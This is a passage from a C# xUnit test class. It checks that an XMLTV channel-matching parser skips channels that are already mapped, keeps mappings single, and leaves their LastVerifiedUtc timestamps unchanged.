        Assert.Single(source.ChannelMappings);
        Assert.False(source.ChannelMappings[0].IsManual);
        Assert.Equal(50, source.ChannelMappings[0].Confidence);
    }

    [Fact]
    public void TestMatchMethodDynamicUpdate()
    {
        // Setup: Run initial MatchChannels() with Confidence=50 matches
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Channel One" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Channel One",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());
        var firstMatchMethod = source.ChannelMappings[0].MatchMethod;
        Assert.NotEmpty(firstMatchMethod);

        // Setup: Clear mappings for second run
        source.ChannelMappings.Clear();
        source.AmbiguousMappings.Clear();
        source.UnmappedChannelIds.Clear();

        // Add back the mapping (simulating persistence)
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = false,
            Confidence = 50,
            MatchMethod = "ConservativeMatch",
        });

        // Action: Run MatchChannels() again - should skip ch1 as already mapped
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        // Verify: Mapping is still single (not duplicated)
        Assert.Single(source.ChannelMappings);
    }

    [Fact]
    public void TestLastVerifiedUtcTimestamp()
    {
        // Setup: Create existing ChannelMapping with old LastVerifiedUtc timestamp
        var source = new ExternalXmltvSource { SourceId = "test", SourceUrl = "http://test.com" };
        var oldTimestamp = DateTime.UtcNow.AddDays(-7);
        source.ChannelMappings.Add(new ExternalChannelMapping
        {
            ExternalChannelId = "ch1",
            ProviderId = "provider-0",
            StreamId = 100,
            IsManual = false,
            Confidence = 50,
            MatchMethod = "ConservativeMatch",
            LastVerifiedUtc = oldTimestamp,
        });

        // Setup: Provider still exists, but channel is already mapped so it will be skipped
        var xmltvChannels = new List<XmltvChannel>
        {
            new() { ChannelId = "ch1", DisplayNames = new List<string> { "Service Channel" } },
        };

        var xtreamChannels = new List<LiveStreamInfo>
        {
            new()
            {
                ProviderIndex = 0,
                StreamId = 100,
                Name = "Service Channel",
                CategoryId = 1,
                IsAdult = false,
            },
        };

        var beforeCall = DateTime.UtcNow;

        // Action: Call MatchChannels()
        // Note: MatchChannels skips already-mapped channels, so LastVerifiedUtc won't be updated
        _parser.MatchChannels(xmltvChannels, xtreamChannels, source, CreateProviderConfigs());

        var afterCall = DateTime.UtcNow;

        // Verify: LastVerifiedUtc is NOT updated since the channel is skipped
        Assert.Single(source.ChannelMappings);
        var timestamp = source.ChannelMappings[0].LastVerifiedUtc;
        // Should remain at old timestamp since the channel was skipped
        Assert.Equal(oldTimestamp, timestamp);
    }
}
